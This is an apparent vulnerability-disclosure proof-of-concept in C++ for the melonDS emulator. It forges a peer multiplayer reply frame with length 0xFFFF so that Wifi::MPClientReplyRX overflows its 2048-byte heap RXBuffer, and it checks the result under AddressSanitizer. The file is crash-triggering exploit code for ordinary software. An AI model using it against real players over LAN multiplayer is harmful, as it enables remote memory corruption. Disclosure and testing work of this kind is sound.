// PoC: Wifi::MPClientReplyRX() copies a peer-controlled frame length into
// RXBuffer[2048] with no bounds check -> up to ~64 KB controlled memcpy
// overflow (heap, mid-object), with the copy source also overread.
//
// src/Wifi.cpp:1523-1562:
//
//     void Wifi::MPClientReplyRX(int client)
//     {
//         ...
//         u8* reply = &MPClientReplies[(client-1)*1024];   // 1024-byte slot
//         framelen = *(u16*)&reply[10];                    // peer bytes!
//         txrate = reply[8];
//         u16 framectl = *(u16*)&reply[12];
//         if (framectl & (1<<14)) { framelen -= crop; memmove(...RXBuffer...); }
//         else framelen -= crop;
//         if (framelen < 0) framelen = 0;
//         memcpy(RXBuffer, reply, 12+framelen);            // RXBuffer[2048]!!
//         ...
//     }
//
// The reply frame content in MPClientReplies comes from a multiplayer peer
// (MP_RecvReplies, see RIND-2026-001 for how a hostile LAN client fills these
// slots). framelen is read from that attacker-controlled data and used
// directly as a memcpy size into the 2048-byte RXBuffer, which is a member
// of the heap-allocated Wifi object inside NDS.
//
// This PoC constructs a real NDS (free BIOS), writes a hostile reply frame
// with framelen=0xFFFF into MPClientReplies[0..1023] (as a peer's reply
// would), and calls the real MPClientReplyRX(1) from libcore.a.
//
// Run:    ASAN_OPTIONS=detect_leaks=0 ./poc_replylen
// Expect: AddressSanitizer heap-buffer-overflow WRITE of size 65547
//         in Wifi::MPClientReplyRX.
//
// NOTE: `#define private public` is a PoC-only access shim; libcore.a is the
// unmodified ASan build.
//
// Build (from the repository root):
//   clang++ -std=c++17 -pthread -fsanitize=address,undefined -I melonDS/src \
//     poc/poc_replylen.cpp poc/platform_shim.cpp \
//     build-asan/src/libcore.a -o poc_replylen

#define private public
#include "NDS.h"
#undef private

#include <cstdio>
#include <cstring>

using namespace melonDS;

int main()
{
    NDS* nds = new NDS();          // real emulator state, free BIOS (too big for stack)
    auto& wifi = nds->Wifi;         // the real embedded Wifi object

    // gate conditions for MPClientReplyRX (all normal during an MP game):
    wifi.IO[Wifi::W_PowerState >> 1] &= ~(1 << 9);   // wifi powered
    wifi.IO[Wifi::W_RXCnt >> 1] |= 0x8000;           // RX enabled
    wifi.IO[Wifi::W_RXBufBegin >> 1] = 0x0000;
    wifi.IO[Wifi::W_RXBufEnd >> 1] = 0x0400;         // Begin != End

    // hostile reply frame in slot 0 (aid=1), as received from a peer:
    u8 reply[1024];
    memset(reply, 0x41, sizeof(reply));
    *(u16*)&reply[10] = 0xFFFF;    // forged frame length
    *(u16*)&reply[12] = 0x0141;    // framectl: bit 14 clear -> plain memcpy path
    memcpy(wifi.MPClientReplies, reply, sizeof(reply));

    printf("poc_replylen: calling MPClientReplyRX(1) with framelen=0xFFFF\n");
    wifi.MPClientReplyRX(1);

    printf("no crash -- not vulnerable\n");
    return 0;
}
